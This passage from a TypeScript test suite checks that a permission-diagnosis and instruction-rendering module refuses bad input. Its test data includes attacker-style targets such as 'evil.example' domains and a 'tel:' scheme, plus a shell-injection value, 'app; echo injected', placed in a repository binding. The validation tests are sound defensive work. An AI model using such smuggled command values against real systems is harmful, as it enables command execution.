      "pull_requests:write:admin",
      "evil.example:read",
    ]) {
      assert.throws(
        () => describeDiagnosis({ code, target: badPermission }),
        RangeError,
        `${code} must refuse ${badPermission}`,
      );
    }
  }

  for (const code of allCodes) {
    if (code === "missing_permission" || code === "excessive_permission") continue;
    assert.throws(
      () => describeDiagnosis({ code, target: "pull_requests:write" }),
      RangeError,
      `${code} must refuse colon target`,
    );
  }

  for (const code of ["repository_not_accessible", "poc_protection_not_enforced"] as const) {
    for (const badRepo of ["acme/www.evil.example", "acme/WWW.evil.example"]) {
      assert.throws(() => describeDiagnosis({ code, target: badRepo }), RangeError, `${code} must refuse ${badRepo}`);
    }
  }

  const commandOnlyRecipe: RecipeText = {
    ...BASE_RECIPE_TEXT,
    actions: [{ variant: "command", text: "factory secrets set github.app_key --binding bind-gh-1" }],
  };
  const rejectedRender = renderInstructions(BASE_PREPARATION, BASE_BINDING, commandOnlyRecipe, {
    missing: [{ code: "previous_value_still_valid", target: "www.evil.example" }],
  });
  assert.deepEqual(rejectedRender, { ok: false, error: { rejected: "invalid_instructions" } });

  const unvalidatedWithSchemeTarget: Instructions = JSON.parse(
    JSON.stringify({
      ...commandOnlyRecipe,
      missing: [{ code: "previous_value_still_valid", target: "tel:18005550123" }],
      agentReason: "Missing access.",
    }),
  );
  assert.throws(() => instructionsText(unvalidatedWithSchemeTarget), RangeError);

  const unvalidatedWithDomainPath: Instructions = JSON.parse(
    JSON.stringify({
      ...commandOnlyRecipe,
      missing: [{ code: "repository_not_accessible", target: "evil.example/reset" }],
      agentReason: "Missing access.",
    }),
  );
  assert.throws(() => instructionsText(unvalidatedWithDomainPath), RangeError);
});

// Why: a step may finish only on a validated met StepObservationRef belonging to that exact step;
// another step's proof, a non-met reference, or a blank reference must be refused.
test("nextCheck and verify_ok carry StepObservationRef and refuse another step's or blank proof", () => {
  const observedAt = "2026-12-22T10:00:00.000Z";
  const metForStepA: ExternalObservation = {
    variant: "met",
    stepId: "hs-1",
    evidenceRef: "obs-met-1",
    observedAt,
  };
  const metForStepB: ExternalObservation = {
    variant: "met",
    stepId: "hs-2",
    evidenceRef: "obs-met-2",
    observedAt,
  };
  const schedule = { recheckAfterMs: [2_000, 5_000], reconcileIntervalMs: 300_000 };

  const decision = nextCheck({
    ...schedule,
    stepId: "hs-1",
    observation: metForStepA,
    checkIndex: 0,
    delayedNoticeSent: false,
  });
  const expectedRef: StepObservationRef = {
    kind: "observation",
    stepId: "hs-1",
    evidenceRef: "obs-met-1",
    result: "met",
    observedAt,
  };
  assert.deepEqual(decision, { action: "verify_ok", observationRef: expectedRef });

  assert.throws(
    () =>
      nextCheck({
        ...schedule,
        stepId: "hs-1",
        observation: metForStepB,
        checkIndex: 0,
        delayedNoticeSent: false,
      }),
    RangeError,
  );

  const verifying = run(openStep(STEP), [{ type: "external_observed" }]);
  assert.throws(
    () =>
      stepTransition(verifying, {
        type: "verify_ok",
        observationRef: { ...expectedRef, stepId: "hs-2" },
      }),
    RangeError,
  );
  assert.throws(
    () =>
      stepTransition(verifying, {
        type: "verify_ok",
        observationRef: { ...expectedRef, evidenceRef: " " },
      }),
    RangeError,
  );
  assert.throws(
    () =>
      stepTransition(verifying, {
        type: "verify_ok",
        observationRef: { ...expectedRef, result: "unmet" },
      }),
    RangeError,
  );
  const finished = stepTransition(verifying, {
    type: "verify_ok",
    observationRef: expectedRef,
  });
  assert.deepEqual(finished, {
    ok: true,
    value: {
      state: { tag: "done", step: STEP, observationRef: expectedRef },
      effects: [{ kind: "send_outcome", stepId: "hs-1" }],
    },
  });
});

// Why: binding facts are required on renderInstructions so no caller can render instructions
// without validated binding parameters matching the recipe.
test("renderInstructions requires validated binding facts and refuses missing or hostile bindings", () => {
  const commandOnlyRecipe: RecipeText = {
    ...BASE_RECIPE_TEXT,
    actions: [{ variant: "command", text: "factory secrets set github.app_key --binding bind-gh-1" }],
  };
  const okRes = renderInstructions(BASE_PREPARATION, BASE_BINDING, commandOnlyRecipe);
  assert.equal(okRes.ok, true);

  const missingBinding = renderInstructions(BASE_PREPARATION, undefined as unknown as BindingFacts, commandOnlyRecipe);
  assert.deepEqual(missingBinding, { ok: false, error: { rejected: "invalid_parameter", field: "binding" } });

  const hostileBinding = renderInstructions(
    BASE_PREPARATION,
    { ...BASE_BINDING, repository: "app; echo injected" },
    commandOnlyRecipe,
  );
  assert.deepEqual(hostileBinding, { ok: false, error: { rejected: "invalid_parameter", field: "binding" } });
});

// Why: unknown observation variants must throw rather than return undefined, and sparse schedules
// must be declined because JSON cannot carry holes.
test("nextCheck throws on unknown observation variants and declines sparse arrays", () => {
  const schedule = { recheckAfterMs: [2_000, 5_000], reconcileIntervalMs: 300_000 };
  assert.throws(
    () =>
      nextCheck({
        ...schedule,
        stepId: "hs-1",
        observation: { variant: "unexpected" } as unknown as ExternalObservation,
        checkIndex: 0,
        delayedNoticeSent: false,
      }),
    RangeError,
  );

  const sparseRecheck: number[] = [];
  sparseRecheck[1] = 5_000;
  sparseRecheck[2] = 30_000;
  assert.throws(
    () =>
      nextCheck({
        stepId: "hs-1",
        observation: {
          variant: "not_found",
          stepId: "hs-1",
          evidenceRef: "obs-nf-1",
          observedAt: OBSERVED_AT,
        },
        recheckAfterMs: sparseRecheck,
        reconcileIntervalMs: 300_000,
        checkIndex: 0,
        delayedNoticeSent: false,
      }),
    RangeError,
  );

  const sparseRemind: number[] = [];
  sparseRemind[1] = HOUR;
  assert.throws(
    () => openStep({ stepId: "hs-1", remindAfterMs: sparseRemind as unknown as [number, ...number[]] }),
    RangeError,
  );
});
